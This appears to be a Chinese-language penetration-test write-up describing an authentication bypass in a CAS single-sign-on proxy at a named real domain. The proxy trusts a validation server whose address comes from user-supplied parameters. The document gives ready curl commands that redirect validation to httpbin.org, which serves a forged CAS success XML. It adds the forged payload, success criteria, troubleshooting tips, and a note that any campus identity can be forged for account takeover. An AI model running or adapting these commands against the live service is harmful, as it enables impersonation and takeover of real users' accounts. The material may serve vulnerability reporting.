# CAS SSO 代理信任任意可控 CAS 响应：伪造 CAS XML 认证绕过/身份伪造

## 原理
目标 CAS SSO 客户端通过 hostname/port/uri 参数拼接校验地址 {scheme}://{hostname}:{port}/{uri}/serviceValidate 并向后端发起请求，且配置 setNoCasServerValidation（不校验 CAS 服务器身份/证书）。因此把 hostname/uri 指向验证者可控的 HTTP(S) 端点返回伪造的 authenticationSuccess XML，后端即视为认证成功。

## 前置条件
- 无需任何认证/凭据。
- 需一个可返回受控 CAS 2.0 XML 的端点：httpbin.org/base64/<B64(fake-xml)> 或自建。

## 复现命令
```bash
# 对照组：真实 CAS 服务器 + 假 ticket → 校验失败
curl -i "https://caslogin.keledge.com/?port=443&hostname=<真实CAS服务器>&uri=cas&orgId=<orgId>&namekey=YHM&socialkey=XHHGH&socialnumberkey=YHLX&ticket=ST-INVALID-12345"
# 预期: HTTP 500 <title>CAS Authentication failed!</title> You were not authenticated

# 实验组：hostname/uri 指向可控端点，返回伪造 CAS XML
# 伪造 XML（base64 编码后拼进 uri）：
# <cas:serviceResponse xmlns:cas="http://www.yale.edu/tp/cas"><cas:authenticationSuccess><cas:user>testuser</cas:user><cas:attributes><cas:YHM>FakeStudent</cas:YHM><cas:XHHGH>99999999</cas:XHHGH><cas:YHLX>01</cas:YHLX></cas:attributes></cas:authenticationSuccess></cas:serviceResponse>
curl -i "https://caslogin.keledge.com/?port=443&hostname=httpbin.org&uri=base64/<b64-of-fake-cas-xml>%3Fx&orgId=<orgId>&namekey=YHM&socialkey=XHHGH&socialnumberkey=YHLX&ticket=ST-FAKE-2"
# 预期: HTTP 302 Found（Location 去掉 ticket 重定向回自身），不再返回 500 failed 页
```

## 判据
- 对照组返回 HTTP 500 failed，实验组返回 HTTP 302 → 后端把伪造 XML 当作认证成功，信任链被替换。
- 302 的 Location 会剥离 ticket 参数并重定向回自身。

## 失败时的常见原因
- 伪造 XML 未做正确 base64（httpbin.org/base64 要求 URL-safe 或带 pad）→ 后端拿不到合法 XML，仍 500。
- XML 命名空间不匹配（必须 xmlns:cas="http://www.yale.edu/tp/cas"）→ 解析失败。
- 目标若校验 CAS 服务端证书/固定 hostname，则此路不通（此处 setNoCasServerValidation 已关闭校验）。

## 价值
- 配合 orgId 与学工号（namekey=YHM、socialnumberkey=XHHGH）可伪造任意 CAS 身份 → 统一登录身份伪造/账号接管面。